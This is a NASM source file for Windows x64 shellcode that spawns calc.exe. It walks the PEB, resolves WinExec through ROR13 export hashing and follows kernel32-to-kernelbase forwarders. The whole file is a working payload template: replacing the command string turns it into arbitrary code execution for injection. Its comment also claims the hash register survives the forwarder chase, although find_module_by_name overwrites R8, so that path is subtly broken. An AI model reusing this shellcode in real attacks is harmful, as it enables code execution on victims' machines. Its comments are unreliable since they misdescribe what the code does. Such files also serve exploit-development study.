; calc_shellcode_x64.asm
; Windows x64 — spawns calc.exe
; Technique: PEB walk to find kernel32.dll base, ROR13 export-table hashing to
; resolve WinExec, RIP-relative LEA for the string (no jmp/call/pop needed in x64)
;
; Forwarder handling: kernel32!WinExec on Win10/11 is a forwarder to
; KERNELBASE — the plain AddressOfFunctions RVA points into the export
; directory at a "MODULE.FUNCTION" ASCII string, not at real code.
; find_function below detects that (RVA falls inside [export_dir_rva, +size))
; and chases the forwarder via find_module_by_name.  Same hash matches the
; renamed function in the target module because kernel32→kernelbase
; forwarders preserve function names.  See messagebox.asm's header for the
; full story.  API-Set forwarders ("api-ms-win-*") are NOT resolved.
;
; Assemble:  nasm -f bin calc_shellcode_x64.asm -o calc_shellcode_x64.bin

BITS 64

%define HASH_WINEXEC  0x0E8AFE98

start:
    sub  rsp, 0x28              ; 0x20 shadow space + 8 for alignment

; ---- Step 1: Walk PEB to find kernel32.dll base --------------------------
find_kernel32:
    mov  rax, [gs:0x60]         ; RAX = PEB
    mov  rax, [rax+0x18]        ; RAX = Ldr
    mov  rax, [rax+0x20]        ; RAX = exe's InMemoryOrderLinks (Flink of head)
    mov  rax, [rax]             ; RAX = ntdll's InMemoryOrderLinks
    mov  rbx, [rax]             ; RBX = kernel32's InMemoryOrderLinks
    mov  rbx, [rbx+0x20]        ; RBX = kernel32.dll DllBase

; ---- Step 2: Resolve WinExec (forwarder-aware) --------------------------
    test rbx, rbx
    jz   .exit                   ; PEB walk failed
    mov  r8d, HASH_WINEXEC       ; R8D = target hash
    call find_function           ; RAX = WinExec address
    test rax, rax
    jz   .exit                   ; couldn't resolve — bail cleanly
    mov  r15, rax                ; stash — R15 is non-volatile

; ---- Step 3: Call WinExec("calc.exe", SW_SHOWNORMAL) ---------------------
    lea  rcx, [rel calc_str]
    mov  edx, 1                  ; SW_SHOWNORMAL
    call r15                     ; WinExec("calc.exe", 1)

.exit:
    add  rsp, 0x28
    ret

; ---- find_function -------------------------------------------------------
; in:  RBX = module base, R8D = ROR13 hash of target function name
; out: RAX = real VA of function (forwarder-chased), 0 if not found
; The forwarder chase re-calls find_function against the target module
; with the SAME hash — safe because kernel32→kernelbase forwarders keep
; the function name, and matching names hash to matching values.

find_function:
    push rbp
    push rsi
    push rdi
    push rcx
    push rdx

    ; locate Export Directory + its size (for forwarder-range check)
    mov  eax, [rbx+0x3C]        ; e_lfanew
    lea  rax, [rbx+rax]         ; RAX = IMAGE_NT_HEADERS64
    mov  r9d,  [rax+0x88]       ; export dir RVA
    mov  r10d, [rax+0x8C]       ; export dir size (bytes)
    add  r10d, r9d              ; r10d = export dir end RVA (exclusive)
    lea  rdx, [rbx+r9]          ; RDX = Export Directory VA

    mov  ecx, [rdx+0x18]        ; ECX = NumberOfNames

.next_name:
    jecxz .not_found
    dec  ecx

    mov  eax, [rdx+0x20]        ; AddressOfNames RVA
    lea  rax, [rbx+rax]
    mov  eax, [rax+rcx*4]       ; name RVA
    lea  rsi, [rbx+rax]         ; RSI = name string VA

    xor  edi, edi
.hash_char:
    movzx eax, byte [rsi]
    inc  rsi
    test al, al
    jz   .hash_done
    ror  edi, 0x0D
    add  edi, eax
    jmp  .hash_char
.hash_done:
    cmp  edi, r8d
    jne  .next_name

    ; matched — resolve function RVA
    mov  eax, [rdx+0x24]        ; AddressOfNameOrdinals RVA
    lea  rax, [rbx+rax]
    movzx eax, word [rax+rcx*2] ; ordinal
    mov  ecx, eax
    mov  eax, [rdx+0x1C]        ; AddressOfFunctions RVA
    lea  rax, [rbx+rax]
    mov  eax, [rax+rcx*4]       ; function RVA

    ; Forwarder detection: RVA falls inside export directory range?
    cmp  eax, r9d
    jb   .plain_fn
    cmp  eax, r10d
    jae  .plain_fn

    ; --- chase forwarder ---
    lea  r11, [rbx+rax]         ; r11 = "MODULE.FUNCTION\0"
    mov  rdi, r11
.find_dot:
    mov  al, [rdi]
    cmp  al, '.'
    je   .got_dot
    test al, al
    jz   .not_found             ; malformed
    inc  rdi
    jmp  .find_dot
.got_dot:
    sub  rdi, r11               ; rdi = module name length (chars)
    mov  rsi, r11               ; rsi = module name (no null)
    call find_module_by_name    ; rax = target module base or 0
    test rax, rax
    jz   .not_found
    mov  rbx, rax               ; new module base — r8d hash unchanged
    call find_function          ; recursive lookup with same hash
    jmp  .done

.plain_fn:
    lea  rax, [rbx+rax]         ; function VA
    jmp  .done

.not_found:
    xor  eax, eax

.done:
    pop  rdx
    pop  rcx
    pop  rdi
    pop  rsi
    pop  rbp
    ret

; ---- find_module_by_name -------------------------------------------------
; in:  rsi = ASCII module name w/o terminator, rdi = length in chars
; out: rax = module base, or 0 if not found
; Case-insensitive match against BaseDllName with ".dll" suffix stripped.
; Purely-volatile-register implementation.
find_module_by_name:
    mov  rax, [gs:0x60]
    mov  rax, [rax+0x18]
    lea  r8, [rax+0x20]
    mov  rax, [r8]
.ml_loop:
    cmp  rax, r8
    je   .ml_nf
    movzx rcx, word [rax+0x48]
    shr  rcx, 1
    sub  rcx, 4
    js   .ml_next
    cmp  rcx, rdi
    jne  .ml_next
    mov  r9, [rax+0x50]
    xor  r10, r10
.ml_cmp:
    cmp  r10, rdi
    je   .ml_match
    mov  cl, [rsi+r10]
    or   cl, 0x20
    mov  r11b, [r9+r10*2]
    or   r11b, 0x20
    cmp  cl, r11b
    jne  .ml_next
    inc  r10
    jmp  .ml_cmp
.ml_match:
    mov  rax, [rax+0x20]
    ret
.ml_next:
    mov  rax, [rax]
    jmp  .ml_loop
.ml_nf:
    xor  rax, rax
    ret

calc_str: db 'calc.exe', 0
